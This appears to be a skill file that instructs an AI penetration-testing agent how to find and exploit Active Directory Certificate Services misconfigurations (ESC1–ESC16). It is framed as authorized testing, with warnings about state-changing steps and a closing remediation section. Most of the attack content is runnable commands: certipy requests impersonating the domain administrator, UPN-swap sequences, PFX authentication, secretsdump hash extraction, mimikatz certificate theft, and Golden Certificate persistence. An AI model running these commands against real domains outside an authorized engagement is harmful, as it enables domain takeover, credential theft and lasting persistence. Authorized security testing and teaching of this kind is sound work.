---
name: ad-adcs-escalation
description: Find and abuse Active Directory Certificate Services — ESC1 through ESC16 (enrollee-supplied SAN, Any Purpose/subCA EKU, enrollment-agent, vulnerable template or CA ACLs, EDITF_ATTRIBUTESUBJECTALTNAME2, web enrollment relay ESC8, NTLM relay to ICPR ESC11, shell-on-CA ESC12, issuance-policy ESC13, weak key mapping ESC14/16, schannel ESC15), plus certificate theft and persistence. Use whenever a CA exists in the domain or certipy reports a vulnerable template.
---

# ADCS escalation (ESC1-ESC16)

Read `ad-engagement-contract`. Enrolling a certificate is **STATE-CHANGING** (4886/4887 on the CA) — authorize, and note that a user certificate stays valid until revoked or expired, which is why ADCS is also a persistence finding.

## 1. Enumerate

```bash
certipy find -u user@corp.local -p '<pass>' -dc-ip <dc> -stdout -vulnerable
certipy find -u user@corp.local -p '<pass>' -dc-ip <dc> -json -output adcs
netexec ldap <dc> -u user -p '<pass>' -M adcs
# Windows-side
Certify.exe find /vulnerable
```

Record: CA name/host, web enrollment enabled, EPA, `EDITF_ATTRIBUTESUBJECTALTNAME2`, every template with `Enrollee Supplies Subject`, client-auth EKU, `requires manager approval = false`, `authorized signatures = 0`, and who holds enrollment rights.

## 2. The escalations, and how to prove each

| ID | Condition | Exploit |
|---|---|---|
| **ESC1** | template allows enrollee-supplied SAN + client auth, low-priv enrollment | `certipy req -u user@corp.local -p '<p>' -ca <CA> -template <T> -upn administrator@corp.local` |
| **ESC2** | template has Any Purpose EKU | enroll, then use the cert as an enrollment agent or for client auth |
| **ESC3** | Certificate Request Agent EKU | enroll agent cert, then `certipy req -on-behalf-of 'CORP\administrator' -pfx agent.pfx` |
| **ESC4** | you have write/GenericAll over a template | rewrite it into an ESC1 template, exploit, **restore it** (`certipy template ... -save-old`) |
| **ESC5** | control over CA objects / PKI container in AD | same as ESC4 at object level |
| **ESC6** | CA has `EDITF_ATTRIBUTESUBJECTALTNAME2` | any template + `-upn administrator@corp.local` |
| **ESC7** | `ManageCA` / `ManageCertificates` on the CA | enable ESC6 flag or approve your own pending request (`certipy ca -enable-template`) |
| **ESC8** | HTTP web enrollment, no EPA | NTLM relay to `/certsrv` — see `ad-coercion-relay` |
| **ESC9/ESC10** | `no-security-extension` / weak `StrongCertificateBindingEnforcement` | certificate mapping abuse via altSecurityIdentities / UPN swap |
| **ESC11** | ICPR RPC without `IF_ENFORCEENCRYPTICERTREQUEST` | relay to the CA's RPC endpoint |
| **ESC12** | CA private key on a YubiHSM, shell on the CA | extract key material from the CA host |
| **ESC13** | template linked to an issuance policy with an OID group link | enroll → membership in the linked group |
| **ESC14** | write over `altSecurityIdentities` | map your cert to a privileged account |
| **ESC15** | schannel + Application Policies (CVE-2024-49019 class, "EKUwu") v1 templates | request with injected application policy |
| **ESC16** | security-extension disabled CA-wide | UPN swap on any template |

Standard proof chain once you hold a PFX:
```bash
certipy auth -pfx administrator.pfx -dc-ip <dc>        # -> TGT + NT hash
export KRB5CCNAME=administrator.ccache
impacket-secretsdump -k -no-pass 'corp.local/administrator@dc01.corp.local'
```

UPN-swap variant (ESC9/ESC10/ESC16) — **STATE-CHANGING**, revert the UPN:
```bash
certipy account update -u user@corp.local -p '<p>' -user victim -upn administrator@corp.local
certipy req -u victim@corp.local -p '<p>' -ca <CA> -template User
certipy account update -u user@corp.local -p '<p>' -user victim -upn victim@corp.local   # restore
certipy auth -pfx administrator.pfx -domain corp.local
```

## 3. Certificate theft and persistence (THEFT1-5)

- Export machine/user certs from a host you own (`certipy -backup`, `mimikatz crypto::capi` / `crypto::cng`, DPAPI-protected keys → `ad-credential-dumping`).
- A stolen user certificate gives a TGT without the password, surviving password resets — call that out explicitly in the finding: **password rotation does not remediate this**.
- Golden Certificate: with the CA private key, forge certificates for anyone (**DESTRUCTIVE / persistence** — demonstrate capability, do not deploy in production).

## 4. Findings and artifacts

Name the template, the exact misconfigured attribute, who could enroll, and what the certificate authenticated as. Artifacts: "enrolled certificate for CORP\\administrator" (**portable**), "TGT for administrator" (**realm**), "NT hash for krbtgt/administrator" (**portable**). Remediation per ESC: remove enrollee-supplied SAN, require manager approval, restrict enrollment rights, enforce EPA + HTTPS on web enrollment, set `StrongCertificateBindingEnforcement=2`, clear `EDITF_ATTRIBUTESUBJECTALTNAME2`.
